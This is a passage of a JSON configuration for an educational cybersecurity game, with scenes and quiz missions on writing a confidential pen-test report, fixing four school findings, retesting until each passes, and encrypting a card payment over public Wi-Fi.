      "say": "**Step 1.** Click the five **sections** in the order the reader finds them: Executive Summary, Scope and Method, Findings, Recommendations and Fixes, Conclusion and Appendix.",
      "on": [
       "s1",
       "s2",
       "s3",
       "s4",
       "s5"
      ],
      "ok": "✅ The reader meets the <b>summary</b> first and the <b>details</b> later.",
      "steps": [
       "Executive Summary",
       "Scope and Method",
       "Findings (highest severity first)",
       "Recommendations and Fixes",
       "Conclusion and Appendix"
      ]
     },
     {
      "k": "choose",
      "t": "Choose what belongs in the Executive Summary",
      "sec": "rep",
      "say": "**Step 2.** Click the **Executive Summary**.",
      "q": "What belongs in it?",
      "opts": [
       "A plain overview: what was tested, the main risks, and what to do first",
       "A joke",
       "The full list of commands used",
       "Only the tester's name"
      ],
      "ans": 0,
      "bad": {
       "2": "Commands belong in the appendix.",
       "3": "It must also explain the risks."
      },
      "ok": "✅ A short, <b>plain</b> overview for managers.",
      "on": "s1"
     },
     {
      "k": "sort",
      "t": "Sort items into Include or Leave out",
      "sec": "rep",
      "say": "**Step 3.** Click each **paper** and decide: **Include** in the report or **Leave out**?",
      "buckets": [
       {
        "l": "Include",
        "c": "#16a34a"
       },
       {
        "l": "Leave out",
        "c": "#dc2626"
       }
      ],
      "items": [
       {
        "o": "i1",
        "txt": "A screenshot with private data hidden.",
        "b": 0,
        "why": "Good evidence."
       },
       {
        "o": "i2",
        "txt": "Step-by-step fix for each finding.",
        "b": 0,
        "why": "The client needs a way forward."
       },
       {
        "o": "i3",
        "txt": "Date, time and tools used.",
        "b": 0,
        "why": "This makes the test repeatable."
       },
       {
        "o": "o1",
        "txt": "Real student passwords written in the report.",
        "b": 1,
        "why": "Never store real secrets."
       },
       {
        "o": "o2",
        "txt": "Blaming the IT teacher by name.",
        "b": 1,
        "why": "Reports describe systems, not blame people."
       },
       {
        "o": "o3",
        "txt": "Jokes about the findings.",
        "b": 1,
        "why": "Keep it professional."
       }
      ],
      "ok": "✅ Include <b>masked evidence</b> and <b>fixes</b>. Never include real secrets, blame or jokes."
     },
     {
      "k": "choose",
      "t": "Say why the report is confidential",
      "sec": "rep",
      "say": "**Step 4.** Click the **Confidential** sign.",
      "q": "Why is the report confidential?",
      "opts": [
       "Because it is colourful",
       "Because teachers dislike reports",
       "Because it is long",
       "It lists every weakness, so in the wrong hands it is a map for attackers"
      ],
      "ans": 3,
      "bad": {
       "0": "Appearance does not matter.",
       "2": "Length is not the reason."
      },
      "ok": "✅ In the wrong hands the report is <b>a map for attackers</b>.",
      "on": "conf"
     },
     {
      "k": "drag",
      "t": "Encrypt the report",
      "sec": "rep",
      "say": "**Step 5.** Drag **The report** onto the **padlock** to encrypt it.",
      "ok": "✅ The report is <b>encrypted</b>.",
      "fx": [
       {
        "o": "report",
        "do": "badge",
        "v": "🔒 Encrypted",
        "c": "#d97706"
       }
      ],
      "nope": "Drop the report on the <b>padlock</b>.",
      "from": "report",
      "to": "lk"
     },
     {
      "k": "drag",
      "t": "Send the report to the named contact",
      "sec": "rep",
      "say": "**Step 6.** Drag the **encrypted report** to the **Principal**, the named client contact.",
      "ok": "✅ Sent <b>encrypted</b>, only to the <b>named client contact</b>.",
      "fx": [
       {
        "o": "prin",
        "do": "badge",
        "v": "📥 Report received",
        "c": "#16a34a"
       }
      ],
      "nope": "Only the <b>named client contact</b> (the Principal) receives the report. Not a teacher, not social media.",
      "from": "report",
      "to": "prin"
     },
     {
      "k": "pick",
      "t": "Spot the unsafe way to send it",
      "sec": "mist",
      "say": "**Step 7.** Click the place that would be an **unsafe** way to share the report.",
      "on": "soc",
      "ok": "✅ Posting it on <b>social media</b> would give attackers a map.",
      "no": {
       "prin": "The Principal is the named contact: that is safe.",
       "teach": "A teacher is not the named contact."
      },
      "fx": [
       {
        "o": "soc",
        "do": "badge",
        "v": "✖ Never post",
        "c": "#dc2626"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Say what the Conclusion and Appendix hold",
      "sec": "rep",
      "say": "**Step 8.** Click the **Conclusion and Appendix**.",
      "q": "What goes in the appendix?",
      "opts": [
       "The Principal's password",
       "Only pictures of cats",
       "Technical details such as commands, dates and tools",
       "Student grades"
      ],
      "ans": 2,
      "bad": {
       "0": "Real passwords never go in a report.",
       "3": "Private data never goes in a report."
      },
      "ok": "✅ The appendix holds <b>technical details</b>, so the summary stays short.",
      "on": "s5"
     }
    ]
   },
   "remediate": {
    "title": "Fix the Findings",
    "q": "Which fix closes which finding?",
    "guide": "hackReport",
    "icon": "🛠️",
    "tag": "GREENFIELD ACADEMY · REMEDIATION",
    "h3": "Greenfield Academy — fixing the four findings",
    "story": "The school now fixes **Nadia's four findings**: SQL injection in the login page, the default admin password, outdated server software and open Telnet port 23. **Remediation** means fixing the **cause**.",
    "env": {
     "floor": "#1e293b",
     "wall": "#1f2f4a",
     "pat": "grid",
     "night": true,
     "accent": "#22c55e"
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8.5,
      "h": 0.95,
      "txt0": "GREENFIELD ACADEMY · REMEDIATION",
      "nolabel": true
     },
     {
      "t": "server",
      "id": "webapp",
      "x": -6.0,
      "z": -3.6,
      "label": "F1 · Login page (SQL injection)",
      "s": 1.0
     },
     {
      "t": "monitor",
      "id": "adm",
      "x": -2.6,
      "z": -3.0,
      "w": 2.5,
      "label": "F2 · Admin panel (admin / admin)",
      "txt": [
       "#b ADMIN PANEL",
       "#r user: admin",
       "#r pass: admin"
      ],
      "stitle": "ADMIN",
      "theme": {
       "bg": "#1c0a0a",
       "bar": "#7f1d1d"
      }
     },
     {
      "t": "server",
      "id": "oldsrv",
      "x": 1.0,
      "z": -3.6,
      "label": "F3 · Old server software",
      "s": 1.0,
      "c": "#7c2d12"
     },
     {
      "t": "fw",
      "id": "fwall",
      "x": 4.4,
      "z": -3.5,
      "label": "F4 · Firewall (Telnet port 23 open)",
      "s": 0.9
     },
     {
      "t": "monitor",
      "id": "fwscr",
      "x": 7.0,
      "z": -3.0,
      "w": 2.2,
      "label": "Firewall rules",
      "txt": [
       "#r Port 23  OPEN",
       "#r Telnet  ON"
      ],
      "stitle": "FIREWALL",
      "theme": {
       "bg": "#1c0a0a",
       "bar": "#7f1d1d"
      }
     },
     {
      "t": "box",
      "id": "param",
      "x": -6.8,
      "z": 0.6,
      "w": 1.7,
      "h": 0.45,
      "d": 0.9,
      "c": "#16a34a",
      "label": "Parameterised queries + input checks"
     },
     {
      "t": "box",
      "id": "hide",
      "x": -4.4,
      "z": 0.6,
      "w": 1.7,
      "h": 0.45,
      "d": 0.9,
      "c": "#dc2626",
      "label": "Hide the login page"
     },
     {
      "t": "box",
      "id": "pwcard",
      "x": -2.0,
      "z": 0.6,
      "w": 1.7,
      "h": 0.45,
      "d": 0.9,
      "c": "#16a34a",
      "label": "Long unique password + MFA"
     },
     {
      "t": "box",
      "id": "admin123",
      "x": 0.4,
      "z": 0.6,
      "w": 1.7,
      "h": 0.45,
      "d": 0.9,
      "c": "#dc2626",
      "label": "Change it to admin123"
     },
     {
      "t": "box",
      "id": "patch",
      "x": 2.8,
      "z": 0.6,
      "w": 1.7,
      "h": 0.45,
      "d": 0.9,
      "c": "#16a34a",
      "label": "Update with the patch cycle"
     },
     {
      "t": "box",
      "id": "rename",
      "x": 5.2,
      "z": 0.6,
      "w": 1.7,
      "h": 0.45,
      "d": 0.9,
      "c": "#dc2626",
      "label": "Rename port 23"
     },
     {
      "t": "person",
      "id": "it",
      "x": 7.2,
      "z": 2.4,
      "c": "#1e293b",
      "style": "suit",
      "label": "School IT manager",
      "r": -40
     },
     {
      "t": "person",
      "id": "nadia",
      "x": -6.4,
      "z": 3.0,
      "c": "#0f766e",
      "style": "hijab",
      "hc": "#7c3aed",
      "label": "Nadia · tester",
      "r": 20
     },
     {
      "t": "doc",
      "id": "rep",
      "x": -0.4,
      "z": 3.4,
      "label": "Report (open)",
      "hc": "#7c3aed",
      "txt": "REPORT (open)\n4 findings\nStatus: OPEN until every finding passes.",
      "w": 1.5,
      "h": 1.9
     }
    ],
    "missions": [
     {
      "k": "sort",
      "t": "Sort 6 fix ideas: closes the cause or not",
      "sec": "rem",
      "say": "**Step 1.** Click each **fix idea** and decide: does it **close the cause** or **not**?",
      "buckets": [
       {
        "l": "Closes the cause",
        "c": "#16a34a"
       },
       {
        "l": "Does not close it",
        "c": "#dc2626"
       }
      ],
      "items": [
       {
        "o": "param",
        "txt": "Parameterised queries + input checks.",
        "b": 0,
        "why": "This stops SQL injection at its cause."
       },
       {
        "o": "hide",
        "txt": "Hide the login page.",
        "b": 1,
        "why": "Hiding does not remove the flaw."
       },
       {
        "o": "pwcard",
        "txt": "Long unique password + MFA.",
        "b": 0,
        "why": "This replaces the default password."
       },
       {
        "o": "admin123",
        "txt": "Change the password to admin123.",
        "b": 1,
        "why": "admin123 is still weak."
       },
       {
        "o": "patch",
        "txt": "Update with the patch cycle.",
        "b": 0,
        "why": "This removes the known flaw."
       },
       {
        "o": "rename",
        "txt": "Rename port 23.",
        "b": 1,
        "why": "A different name does not close the port."
       }
      ],
      "ok": "✅ A real fix removes the <b>cause</b>, not just the symptom."
     },
     {
      "k": "drag",
      "t": "Fix finding 1: SQL injection",
      "sec": "rem",
      "say": "**Step 2.** Drag **Parameterised queries + input checks** onto the **Login page** server.",
      "ok": "✅ <b>Parameterised queries</b> and input checks close the SQL injection.",
      "fx": [
       {
        "o": "webapp",
        "do": "badge",
        "v": "✔ F1 fixed",
        "c": "#16a34a"
       }
      ],
      "nope": "SQL injection is fixed with <b>parameterised queries</b>. Drop that card on the <b>Login page</b>.",
      "from": "param",
      "to": "webapp"
     },
     {
      "k": "form",
      "t": "Fix finding 2: the default admin password",
      "sec": "rem",
      "say": "**Step 3.** Click the **Admin panel** and set a safe login.",
      "fields": [
       {
        "id": "p",
        "l": "Password",
        "opts": [
         "admin123",
         "Keep admin",
         "Long and unique"
        ],
        "ans": 2
       },
       {
        "id": "m",
        "l": "MFA (second step)",
        "opts": [
         "OFF",
         "ON"
        ],
        "ans": 1,
        "hint": "Add MFA to the admin panel."
       }
      ],
      "ok": "✅ A <b>long unique password</b> with <b>MFA</b> replaces admin / admin.",
      "on": "adm",
      "fx": [
       {
        "o": "adm",
        "do": "screen",
        "v": [
         "#b ADMIN PANEL",
         "#g Password: long, unique",
         "#g MFA: ON"
        ]
       },
       {
        "o": "adm",
        "do": "badge",
        "v": "✔ F2 fixed",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "drag",
      "t": "Fix finding 3: outdated software",
      "sec": "rem",
      "say": "**Step 4.** Drag **Update with the patch cycle** onto the **Old server**.",
      "ok": "✅ The <b>patch cycle</b> (test, back up, patch, re-scan) updates the old software.",
      "fx": [
       {
        "o": "oldsrv",
        "do": "badge",
        "v": "✔ F3 fixed (patched)",
        "c": "#16a34a"
       }
      ],
      "nope": "Old software is updated with the <b>patch cycle</b>. Drop that card on the <b>Old server</b>.",
      "from": "patch",
      "to": "oldsrv"
     },
     {
      "k": "form",
      "t": "Fix finding 4: Telnet port 23",
      "sec": "rem",
      "say": "**Step 5.** Click the **Firewall** and fix the dangerous open port.",
      "fields": [
       {
        "id": "r",
        "l": "Firewall rule for port 23",
        "opts": [
         "Block / close it",
         "Allow, but rename it"
        ],
        "ans": 0,
        "hint": "Close the port in the firewall."
       },
       {
        "id": "s",
        "l": "Telnet service",
        "opts": [
         "Switch it off",
         "Leave it on"
        ],
        "ans": 0,
        "hint": "Switch off the service too."
       }
      ],
      "ok": "✅ <b>Port 23 is closed</b> in the firewall and <b>Telnet is switched off</b>.",
      "on": "fwall",
      "fx": [
       {
        "o": "fwscr",
        "do": "screen",
        "v": [
         "#g Port 23  CLOSED",
         "#g Telnet  OFF"
        ]
       },
       {
        "o": "fwall",
        "do": "badge",
        "v": "✔ F4 fixed",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Say why hiding the login does not fix it",
      "sec": "rem",
      "say": "**Step 6.** Click the **Hide the login page** card.",
      "q": "Why does hiding the login page not fix SQL injection?",
      "opts": [
       "Because hidden pages are slow",
       "It does fix it",
       "The flaw is still there; hiding does not remove the cause",
       "Because users like it"
      ],
      "ans": 2,
      "bad": {
       "0": "Speed is not the issue.",
       "1": "Hiding does not remove the flaw."
      },
      "ok": "✅ <b>Remediation fixes the cause</b>, not the symptom.",
      "on": "hide"
     },
     {
      "k": "choose",
      "t": "Know what comes after the fixes",
      "sec": "ret",
      "say": "**Step 7.** Click the **Report**.",
      "q": "The school says \"all four fixed\". What does Nadia do next?",
      "opts": [
       "Send the report to the press",
       "Close the report immediately",
       "Delete the report",
       "Retest to prove each fix works"
      ],
      "ans": 3,
      "bad": {
       "1": "A fix that was never checked may not work.",
       "2": "The report stays as evidence."
      },
      "ok": "✅ Only a <b>retest</b> can prove that a fix works.",
      "on": "rep"
     },
     {
      "k": "pick",
      "t": "Spot the fixes that are only pretend",
      "sec": "mist",
      "say": "**Step 8.** Click one fix card that is **only a pretend fix** (the cause is still there).",
      "on": "admin123",
      "ok": "✅ <b>admin123</b> is still a weak password — the cause remains.",
      "no": {
       "param": "That is a real fix.",
       "pwcard": "That is a real fix.",
       "patch": "That is a real fix."
      },
      "fx": [
       {
        "o": "admin123",
        "do": "badge",
        "v": "✖ Still weak",
        "c": "#dc2626"
       }
      ]
     }
    ]
   },
   "retest": {
    "title": "Retest and Close",
    "q": "How do we prove that the fixes worked?",
    "guide": "hackReport",
    "icon": "🔁",
    "tag": "GREENFIELD ACADEMY · RETEST",
    "h3": "Greenfield Academy — the retest",
    "story": "The school fixed all four findings. **Nadia** retests. **Telnet port 23** has opened again after a restart. She fixes the **startup setting**, retests again, and closes the report with a **closing note**.",
    "env": {
     "floor": "#1e293b",
     "wall": "#1f2f4a",
     "pat": "grid",
     "night": true,
     "accent": "#22c55e"
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8.5,
      "h": 0.95,
      "txt0": "GREENFIELD ACADEMY · RETEST AND CLOSE",
      "nolabel": true
     },
     {
      "t": "server",
      "id": "f1",
      "x": -6.4,
      "z": -3.6,
      "label": "F1 · SQL injection",
      "s": 0.95
     },
     {
      "t": "monitor",
      "id": "f2",
      "x": -3.2,
      "z": -3.0,
      "w": 2.4,
      "label": "F2 · Admin password",
      "txt": [
       "#g Long password + MFA"
      ],
      "stitle": "ADMIN"
     },
     {
      "t": "server",
      "id": "f3",
      "x": 0.0,
      "z": -3.6,
      "label": "F3 · Server software",
      "s": 0.95
     },
     {
      "t": "fw",
      "id": "f4",
      "x": 3.2,
      "z": -3.5,
      "label": "F4 · Telnet port 23 (Firewall)",
      "s": 0.9
     },
     {
      "t": "monitor",
      "id": "rep",
      "x": 6.6,
      "z": -3.0,
      "w": 2.8,
      "label": "Report status",
      "txt": [
       "#r REPORT: OPEN",
       "#m 4 findings"
      ],
      "stitle": "REPORT",
      "theme": {
       "bg": "#1c0a0a",
       "bar": "#7f1d1d"
      }
     },
     {
      "t": "pc",
      "id": "rtpc",
      "x": -5.8,
      "z": 0.6,
      "label": "Retest terminal",
      "txt": [
       "#g nadia@testlab:~$",
       "#m retest all",
       "#m disable telnet"
      ],
      "stitle": "RETEST TERMINAL",
      "theme": {
       "bg": "#020617",
       "bar": "#14532d"
      },
      "mw": 1.7
     },
     {
      "t": "board",
      "id": "note",
      "x": -1.4,
      "z": 2.0,
      "label": "Closing note",
      "w": 3.2,
      "h": 1.8,
      "txt": [
       "#b CLOSING NOTE",
       "#m Retest date: ____",
       "#m Evidence: ____",
       "#m Checked by: ____"
      ],
      "stitle": "NOTE"
     },
     {
      "t": "box",
      "id": "stamp",
      "x": 3.4,
      "z": 1.8,
      "w": 1.2,
      "h": 0.5,
      "d": 0.9,
      "c": "#16a34a",
      "label": "CLOSED stamp"
     },
     {
      "t": "person",
      "id": "nadia",
      "x": -3.4,
      "z": 2.4,
      "c": "#0f766e",
      "style": "hijab",
      "hc": "#7c3aed",
      "label": "Nadia · tester",
      "r": 15
     },
     {
      "t": "person",
      "id": "it",
      "x": 6.4,
      "z": 1.4,
      "c": "#1e293b",
      "style": "suit",
      "label": "School IT manager",
      "r": -40
     }
    ],
    "missions": [
     {
      "k": "cmd",
      "t": "Run the retest of all 4 findings",
      "sec": "ret",
      "say": "**Step 1.** Click the **Retest terminal** and type  <b>retest all</b>.",
      "cmds": [
       {
        "accept": [
         "retest all"
        ],
        "out": [
         "Retest of Greenfield Academy findings",
         "#g F1 SQL injection ...... PASS",
         "#g F2 Admin password .... PASS",
         "#g F3 Server software ... PASS",
         "#r F4 Telnet port 23 .... FAIL (port 23 is open again after the restart)",
         "#y Report cannot be closed"
        ],
        "fx": [
         {
          "o": "f1",
          "do": "badge",
          "v": "PASS",
          "c": "#16a34a"
         },
         {
          "o": "f2",
          "do": "badge",
          "v": "PASS",
          "c": "#16a34a"
         },
         {
          "o": "f3",
          "do": "badge",
          "v": "PASS",
          "c": "#16a34a"
         },
         {
          "o": "f4",
          "do": "badge",
          "v": "FAIL",
          "c": "#dc2626"
         },
         {
          "o": "f4",
          "do": "glow",
          "v": "#ef4444"
         },
         {
          "o": "rep",
          "do": "screen",
          "v": [
           "#r REPORT: OPEN",
           "#y 3 pass · 1 FAIL"
          ]
         }
        ],
        "hint": "Type: retest all"
       }
      ],
      "ok": "✅ A retest runs the <b>same tests again</b>. F4 <b>failed</b>: port 23 opened again after a restart.",
      "q": "Type the command and press <b>Enter</b>.",
      "screen": "rtpc",
      "prompt": "nadia@testlab:~$",
      "on": "rtpc"
     },
     {
      "k": "pick",
      "t": "Stop the CLOSED stamp",
      "sec": "mist",
      "say": "**Step 2.** Someone wants to stamp the report **CLOSED** now, with one test failed. Click the **stamp** to stop it.",
      "on": "stamp",
      "ok": "✅ <b>Closing a report with a failed item</b> is a mistake. A finding is closed only when it passes.",
      "no": {
       "rep": "The report must stay open until every finding passes."
      },
      "fx": [
       {
        "o": "stamp",
        "do": "badge",
        "v": "⛔ Not yet",
        "c": "#dc2626"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Decide what to do with the failed item",
      "sec": "ret",
      "say": "**Step 3.** Click the failed **F4** firewall.",
      "q": "F4 shows FAIL. What now?",
      "opts": [
       "Fix the cause, then retest again",
       "Close the report anyway, 3 of 4 is good",
       "Remove F4 from the report",
       "Ignore it"
      ],
      "ans": 0,
      "bad": {
       "1": "A finding is closed only when it passes.",
       "2": "Never hide a failed item."
      },
      "ok": "✅ Fix the <b>cause</b>, then <b>retest</b>. The failure stays in the report until it passes.",
      "on": "f4"
     },
     {
      "k": "cmd",
      "t": "Fix the cause: Telnet starts at startup",
      "sec": "ret",
      "say": "**Step 4.** Telnet starts again at every restart. Click the **Retest terminal** and type  <b>disable telnet</b>  to stop it starting.",
      "cmds": [
       {
        "accept": [
         "disable telnet",
         "systemctl disable telnet"
        ],
        "out": [
         "Telnet startup setting: Automatic -> DISABLED",
         "#g Telnet service stopped",
         "#g Port 23: CLOSED (stays closed after restart)"
        ],
        "fx": [
         {
          "o": "f4",
          "do": "badge",
          "v": "Cause fixed",
          "c": "#d97706"
         }
        ],
        "hint": "Type: disable telnet"
       }
      ],
      "ok": "✅ The <b>cause</b> was the startup setting. Now port 23 stays closed after a restart.",
      "screen": "rtpc",
      "prompt": "nadia@testlab:~$",
      "on": "rtpc"
     },
     {
      "k": "cmd",
      "t": "Retest again until everything passes",
      "sec": "ret",
      "say": "**Step 5.** Type  <b>retest all</b>  again.",
      "cmds": [
       {
        "accept": [
         "retest all"
        ],
        "out": [
         "Retest of Greenfield Academy findings",
         "#g F1 SQL injection ...... PASS",
         "#g F2 Admin password .... PASS",
         "#g F3 Server software ... PASS",
         "#g F4 Telnet port 23 .... PASS (after restart too)",
         "#g All 4 findings passed"
        ],
        "fx": [
         {
          "o": "f4",
          "do": "badge",
          "v": "PASS",
          "c": "#16a34a"
         },
         {
          "o": "f4",
          "do": "glow",
          "v": "#22c55e"
         },
         {
          "o": "rep",
          "do": "screen",
          "v": [
           "#y REPORT: READY",
           "#g 4 of 4 pass",
           "#m Write the closing note"
          ]
         }
        ],
        "hint": "Type: retest all"
       }
      ],
      "ok": "✅ <b>All four findings pass.</b> The failure is kept in the report history.",
      "screen": "rtpc",
      "prompt": "nadia@testlab:~$",
      "on": "rtpc"
     },
     {
      "k": "form",
      "t": "Write the closing note",
      "sec": "ret",
      "say": "**Step 6.** Click the **Closing note** and complete it.",
      "fields": [
       {
        "id": "d",
        "l": "Retest date",
        "opts": [
         "The date of the final retest",
         "Next year",
         "Left empty"
        ],
        "ans": 0,
        "hint": "Include the date."
       },
       {
        "id": "e",
        "l": "Evidence",
        "opts": [
         "Retest results: all 4 findings pass",
         "Only the word \"done\"",
         "My opinion about the school"
        ],
        "ans": 0,
        "hint": "Include evidence."
       },
       {
        "id": "c",
        "l": "Checked by",
        "opts": [
         "Anonymous",
         "Nobody",
         "Nadia Hassan (name of the checker)"
        ],
        "ans": 2,
        "hint": "Name the person who checked."
       }
      ],
      "ok": "✅ A closing note has the <b>retest date</b>, the <b>evidence</b> and the <b>checker's name</b>.",
      "on": "note",
      "fx": [
       {
        "o": "note",
        "do": "screen",
        "v": [
         "#b CLOSING NOTE",
         "#g Retest date: final retest",
         "#g Evidence: all 4 pass",
         "#g Checked by: Nadia Hassan"
        ]
       },
       {
        "o": "note",
        "do": "badge",
        "v": "✔ Complete",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "drag",
      "t": "Close the report",
      "sec": "ret",
      "say": "**Step 7.** Everything passed and the note is written. Drag the **CLOSED stamp** onto the **Report status** screen.",
      "ok": "✅ The report is <b>CLOSED</b> with the date and the evidence.",
      "fx": [
       {
        "o": "rep",
        "do": "screen",
        "v": [
         "#g REPORT: CLOSED",
         "#g 4 of 4 pass",
         "#m Date + evidence + checker"
        ]
       },
       {
        "o": "rep",
        "do": "badge",
        "v": "✔ CLOSED",
        "c": "#16a34a"
       }
      ],
      "nope": "Drop the stamp on the <b>Report status</b> screen.",
      "from": "stamp",
      "to": "rep"
     },
     {
      "k": "choose",
      "t": "Say why we retest",
      "sec": "ret",
      "say": "**Step 8.** Click the **F2 Admin password** screen.",
      "q": "Why do we retest after the fixes?",
      "opts": [
       "To annoy the school",
       "To prove that each fix really works",
       "To change the scope",
       "Because the report is short"
      ],
      "ans": 1,
      "bad": {
       "0": "A retest is part of the job.",
       "3": "Length is not the reason."
      },
      "ok": "✅ A retest <b>proves</b> that each fix works.",
      "on": "f2"
     }
    ]
   },
   "w15Pay": {
    "title": "Sara Pays Online",
    "q": "How does encryption protect a payment on public Wi-Fi?",
    "guide": "cryptoW15",
    "icon": "💳",
    "tag": "CRYPTO CAFÉ · PUBLIC WI-FI",
    "h3": "Crypto Café — paying on public Wi-Fi",
    "story": "**Sara** pays for a laptop from a café. Her phone sends the card number over **public Wi-Fi**, where a **hacker** is listening. Follow the data from her phone to the **bank**.",
    "env": {
     "floor": "#2a2118",
     "wall": "#3b2f24",
     "pat": "wood",
     "accent": "#f59e0b"
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8,
      "h": 0.95,
      "txt0": "CRYPTO CAFÉ · PUBLIC WI-FI",
      "nolabel": true
     },
     {
      "t": "person",
      "id": "sara",
      "x": -6.2,
      "z": -0.6,
      "c": "#0f766e",
      "style": "hijab",
      "hc": "#be185d",
      "label": "Sara",
      "r": 20
     },
     {
      "t": "table",
      "id": "tb",
      "x": -6.0,
      "z": 1.6,
      "w": 2.2,
      "d": 1.4,
      "c": "#92400e",
      "pick": false
     },
     {
      "t": "phone",
      "id": "sph",
      "x": -6.0,
      "z": 1.6,
      "y": 0.88,
      "label": "Sara's phone",
      "txt": [
       "#w PAY 500 SAR",
       "#y Card 4111 2222"
      ],
      "stitle": "SHOP APP",
      "timer": false,
      "s": 1.25
     },
     {
      "t": "wifi",
      "id": "wifi",
      "x": -2.6,
      "z": -3.6,
      "label": "Public Wi-Fi",
      "s": 1.2
     },
     {
      "t": "person",
      "id": "eve",
      "x": -1.4,
      "z": 2.2,
      "c": "#111827",
      "style": "hood",
      "label": "Hacker",
      "r": -15
     },
     {
      "t": "laptop",
      "id": "hlap",
      "x": 0.2,
      "z": 2.6,
      "label": "Hacker's laptop",
      "txt": [
       "#r CAPTURED:",
       "#m waiting…"
      ],
      "stitle": "SNIFFER"
     },
     {
      "t": "cloud",
      "id": "net",
      "x": 1.4,
      "z": -3.8,
      "label": "Internet"
     },
     {
      "t": "bank",
      "id": "bank",
      "x": 5.6,
      "z": -4.0,
      "label": "Bank"
     },
     {
      "t": "server",
      "id": "bsv",
      "x": 5.8,
      "z": 0.2,
      "label": "Bank server",
      "s": 1.1
     },
     {
      "t": "monitor",
      "id": "bmon",
      "x": 2.7,
      "z": 0.9,
      "w": 1.9,
      "label": "Bank screen",
      "txt": [
       "#m waiting for",
       "#m payment…"
      ],
      "stitle": "PAYMENTS"
     },
     {
      "t": "board",
      "id": "spy",
      "x": -4.2,
      "z": 4.0,
      "w": 2.8,
      "h": 1.5,
      "label": "Spy note",
      "txt": [
       "#b SECRET RULE:",
       "#w HELLO → KHOOR",
       "#y spy sees: KHOOR"
      ],
      "stitle": "THE NOTE"
     },
     {
      "t": "doc",
      "id": "contract",
      "x": 3.6,
      "z": 3.6,
      "w": 1.3,
      "h": 1.7,
      "label": "Signed contract",
      "txt": "CONTRACT\nencrypted · hashed · signed",
      "icon": "✍️"
     },
     {
      "t": "board",
      "id": "goals",
      "x": 6.4,
      "z": 3.4,
      "w": 2.8,
      "h": 1.5,
      "label": "4 goals",
      "txt": [
       "#b CONFIDENTIALITY",
       "#b INTEGRITY",
       "#b AUTHENTICATION",
       "#b NON-REPUDIATION"
      ],
      "stitle": "GOALS"
     }
    ],
    "links": [
     {
      "id": "l1",
      "a": "sph",
      "b": "wifi",
      "c": "#94a3b8",
      "pk": 3
     },
     {
      "id": "l2",
      "a": "wifi",
      "b": "net",
      "c": "#94a3b8"
     },
     {
      "id": "l3",
      "a": "net",
      "b": "bsv",
      "c": "#94a3b8"
     },
     {
      "id": "l4",
      "a": "wifi",
      "b": "hlap",
      "c": "#ef4444",
      "pc": "#fca5a5",
      "pk": 2
     }
    ],
    "missions": [
     {
      "k": "choose",
      "t": "Say what the phone does to the card number",
      "sec": "intro",
      "on": "sph",
      "say": "**Step 1.** Sara presses PAY. Click **Sara's phone**.",
      "q": "What does the phone do with the card number **before** it sends it?",
      "opts": [
       "It sends it as normal readable text",
       "It encrypts it into ciphertext",
       "It deletes the card number",
       "It prints the card number"
      ],
      "ans": 1,
      "bad": {
       "0": "Readable text on public Wi-Fi can be stolen.",
       "2": "The bank needs the card number to approve the payment."
      },
      "ok": "✅ The phone <b>encrypts</b> the card number: readable <b>plaintext</b> becomes secret <b>ciphertext</b>.",
      "fx": [
       {
        "o": "sph",
        "do": "screen",
        "v": [
         "#g ENCRYPTED",
         "#y 7F3A9C 1B..."
        ]
       },
       {
        "o": "l1",
        "do": "color",
        "v": "#22c55e"
       },
       {
        "o": "l2",
        "do": "color",
        "v": "#22c55e"
       },
       {
        "o": "l3",
        "do": "color",
        "v": "#22c55e"
       }
      ]
     },
     {
      "k": "seq",
      "t": "Follow the payment from phone to bank",
      "sec": "intro",
      "say": "**Step 2.** Click the path of the payment **in order**: from Sara's phone to the place where it is decrypted.",
      "on": [
       "sph",
       "wifi",
       "net",
       "bsv"
      ],
      "steps": [
       "Public Wi-Fi",
       "Internet",
       "Bank server"
      ],
      "ok": "✅ Phone → <b>Public Wi-Fi</b> → <b>Internet</b> → <b>Bank server</b>. The data stays encrypted on the whole way.",
      "fx": [
       {
        "o": "bsv",
        "do": "pulse",
        "v": 1800
       }
      ]
     },
     {
      "k": "choose",
      "t": "Say what the hacker captures",
      "sec": "intro",
      "on": "hlap",
      "say": "**Step 3.** The hacker captures the data on the café Wi-Fi. Click the **Hacker's laptop**.",
      "q": "What does the hacker see?",
      "opts": [
       "Sara's full card number",
       "Only unreadable text (ciphertext)",
       "Sara's PIN code",
       "The bank's secret key"
      ],
      "ans": 1,
      "bad": {
       "0": "The card number was encrypted before it left the phone.",
       "3": "The key is never sent with the data."
      },
      "ok": "✅ The hacker sees only <b>unreadable text</b>. Without the key it is useless.",
      "fx": [
       {
        "o": "hlap",
        "do": "screen",
        "v": [
         "#r CAPTURED:",
         "#y 7F3A9C 1B 0E",
         "#m ??? unreadable"
        ]
       },
       {
        "o": "eve",
        "do": "badge",
        "v": "🤷 unreadable",
        "c": "#d97706"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Explain how the bank reads the card number",
      "sec": "intro",
      "on": "bsv",
      "say": "**Step 4.** The data arrives at the bank. Click the **Bank server**.",
      "q": "How does the bank read the card number?",
      "opts": [
       "It guesses it",
       "It asks the hacker",
       "It decrypts the ciphertext with the secret key",
       "It reads it — the data was never encrypted"
      ],
      "ans": 2,
      "bad": {
       "1": "The hacker cannot read it either.",
       "3": "It was encrypted on the phone."
      },
      "ok": "✅ The bank <b>decrypts</b> the ciphertext with the <b>secret key</b> and approves the payment.",
      "fx": [
       {
        "o": "bmon",
        "do": "screen",
        "v": [
         "#g PAY 500 SAR",
         "#g ✔ APPROVED"
        ]
       },
       {
        "o": "bsv",
        "do": "badge",
        "v": "🔓 decrypted",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "form",
      "t": "Name plaintext, ciphertext, encryption and decryption",
      "sec": "intro",
      "say": "**Step 5.** Complete the **cryptography words** for this payment.",
      "fields": [
       {
        "id": "a",
        "l": "Readable card number",
        "opts": [
         "ciphertext",
         "plaintext",
         "key"
        ],
